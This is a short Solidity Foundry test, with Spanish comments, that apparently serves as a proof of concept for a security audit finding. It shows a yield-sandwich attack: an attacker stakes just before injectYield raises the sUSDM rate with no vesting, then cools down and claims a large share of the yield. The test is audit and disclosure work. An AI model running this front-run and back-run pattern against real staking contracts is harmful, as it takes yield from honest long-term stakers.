// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;
import "../c4/C4Submission.t.sol";
import {console2} from "forge-std/Test.sol";

/// Hallazgo candidato: injectYield sube la tasa de sUSDM de golpe (sin vesting). Quien deposita justo antes
/// y pide cooldown justo después congela su parte del rendimiento sin haber estado expuesto el periodo.
contract YieldSandwich is C4Submission {
    function test_sandwich_de_rendimiento() public {
        _deposit(user1, 500_000e6);
        _stake(user1, 500_000e6);             // staker honesto de largo plazo
        vm.warp(block.timestamp + 30 days);

        uint256 y = config.maxYieldPerInjection();
        if (y > 10_000e6) y = 10_000e6;
        _deposit(user2, 500_000e6);
        _deposit(user2, y);       // el atacante prepara USDM
        vm.prank(user2); usdm.transfer(address(vault), y);  // simula el USDM de rendimiento que trae el vault

        // Front-run: el atacante deposita en sUSDM justo antes de la inyección
        _stake(user2, 500_000e6);
        vm.startPrank(address(vault));
        usdm.approve(address(susdm), y);
        susdm.injectYield(y);
        vm.stopPrank();
        // Back-run: pide cooldown de todo de inmediato
        uint256 shares = susdm.balanceOf(user2);
        vm.prank(user2);
        uint256 id = susdm.cooldownShares(shares);
        vm.warp(block.timestamp + config.unstakeCooldown() + 1);
        uint256 before = usdm.balanceOf(user2);
        vm.prank(user2); susdm.claimUnstake(id);
        uint256 got = usdm.balanceOf(user2) - before;
        console2.log("rendimiento inyectado", y);
        console2.log("ganancia del atacante (estuvo staked 1 bloque)", got - 500_000e6);
        assertGt(got, 500_000e6 + y / 3, "se llevo una parte grande del rendimiento");
    }
}
